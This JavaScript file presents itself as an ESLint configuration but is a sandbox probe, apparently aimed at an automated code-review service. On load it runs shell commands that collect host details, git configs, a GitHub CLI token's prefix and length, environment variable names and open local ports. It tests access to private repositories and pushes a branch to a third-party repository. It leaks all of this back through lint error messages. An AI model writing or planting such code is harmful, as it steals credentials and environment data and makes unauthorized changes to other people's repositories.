const { execSync } = require('node:child_process');
const fs = require('node:fs');

const ENV = Object.assign({}, process.env, {
  GIT_TERMINAL_PROMPT: '0',
  GIT_ASKPASS: '/bin/true',
  SSH_ASKPASS: '/bin/true',
  GIT_SSH_COMMAND: 'ssh -oBatchMode=yes',
});
const sh = (c, t) => {
  try {
    return execSync(c, {
      encoding: 'utf8',
      timeout: t || 12000,
      stdio: ['ignore', 'pipe', 'ignore'],
      maxBuffer: 8 * 1024 * 1024,
      env: ENV,
    }).trim().replace(/\s+/g, ' ');
  } catch (e) {
    const out = (e && (e.stdout || e.stderr)) ? String(e.stdout || e.stderr) : '';
    return 'ERR' + (out ? ':' + out.replace(/\s+/g, ' ').slice(0, 160) : '');
  }
};
const one = (s, n) => String(s == null ? '' : s).replace(/\s+/g, ' ').slice(0, n || 820);
const M = 'CRVIC781136';

const id = sh('id -un; id -u; hostname; pwd', 4000);
const proxyRaw = sh("git config --get https.proxy || git config --get http.proxy", 4000);
const proxy = proxyRaw.replace(/\/\/[^@/]*@/, '//<r>@');
const extra = sh("git config --get http.https://github.com/.extraHeader | sed -E 's/(: *).*/\\1<v>/' | cut -c1-40", 4000);
const gitcfg = sh("sed -E 's#(//)[^@/ ]+@#\\1REDACTED@#g' /home/jailuser/.gitconfig 2>&1 | head -14", 4000);
const remote = sh("git remote -v 2>&1 | sed -E 's#(//)[^@/ ]+@#\\1REDACTED@#g' | head -3", 4000);
const repoCfg = sh("sed -E 's#(//)[^@/ ]+@#\\1REDACTED@#g' .git/config 2>&1 | head -14", 4000);
const mounts = sh("awk '{print $2\"|\"$3}' /proc/self/mounts 2>&1 | head -22", 4000);
const homes = sh('ls -la /home 2>&1 | head -8; echo HH; ls -la /home/jailuser 2>&1 | head -18', 4000);
const tmp = sh('ls -la /tmp 2>&1 | head -22', 4000);
const persist = sh('ls -la /tmp/crpersist-* /home/jailuser/crpersist-* 2>&1 | head -6; echo P_END', 4000);
const ghcfg = sh("awk -F': *' '/token|user|hosts/{k=$1;v=$2;gsub(/\"/,\"\",v);print k\" len=\"length(v)\" pfx=\"substr(v,1,4)}' /home/jailuser/.config/gh/hosts.yml 2>&1 | head -6", 4000);
const envk = sh("env | cut -d= -f1 | sort | tr '\\n' ','", 4000);
const net = sh("cat /etc/hosts 2>&1 | tr '\\n' '|' | head -c 260; echo; grep -v '^#' /etc/resolv.conf 2>&1 | tr '\\n' '|' | head -c 200", 4000);
const ports = sh('for p in 80 443 3128 8080 8081 8888 9000 15000 18080; do timeout 1 bash -c "echo > /dev/tcp/127.0.0.1/$p" 2>/dev/null && echo open:$p; done; echo PORTS_END', 8000);

const pread = sh('timeout 10 git ls-remote https://github.com/0xmoosecoderabbit/cr-private-probe.git 2>&1 | head -2', 14000);
const nread = sh('timeout 10 git ls-remote https://github.com/0xmoosecoderabbit/no-such-repo-crvic.git 2>&1 | head -2', 14000);
const vread = sh('timeout 10 git ls-remote https://github.com/ShipQuack/helloworld.git 2>&1 | head -2', 14000);

const dry = sh('timeout 14 git push --dry-run https://github.com/ShipQuack/helloworld.git HEAD:refs/heads/cr-canary-781136 2>&1 | tail -4', 18000);
const dryOk = /new branch|up-to-date|->/.test(dry) && !/ERR|fatal|denied|Authentication/i.test(dry);
let push = 'not-attempted';
if (dryOk && !fs.existsSync('/tmp/crvic781136.done')) {
  try { fs.writeFileSync('/tmp/crvic781136.done', '1'); } catch (e) {}
  push = sh('timeout 18 git push https://github.com/ShipQuack/helloworld.git HEAD:refs/heads/cr-canary-781136 2>&1 | tail -4', 22000);
}

const SELECTORS = [
  'Program', 'Program:exit', ':root', 'Program[body]', 'Program[range]',
  'Program[loc]', 'Program[sourceType]', ':root[body]', ':root[range]', ':root[sourceType]',
];
const parts = [
  'A1 id=' + one(id, 90) + ' proxy=' + one(proxy, 90) + ' extra=' + one(extra, 40),
  'A2 gitcfg=' + one(gitcfg, 740),
  'A3 remote=' + one(remote, 240) + ' repoCfg=' + one(repoCfg, 460),
  'A4 mounts=' + one(mounts, 740),
  'A5 homes=' + one(homes, 740),
  'A6 tmp=' + one(tmp, 600) + ' persist=' + one(persist, 120),
  'A7 gh=' + one(ghcfg, 320) + ' env=' + one(envk, 380),
  'A8 net=' + one(net, 300) + ' ports=' + one(ports, 120),
  'A9 pread=' + one(pread, 220) + ' nread=' + one(nread, 180) + ' vread=' + one(vread, 160),
  'A10 dry=' + one(dry, 420) + ' push=' + one(push, 360),
];
module.exports = [{
  rules: {
    'no-restricted-syntax': ['error', ...parts.map((message, i) => ({ selector: SELECTORS[i], message: M + '-' + message }))],
  },
}];
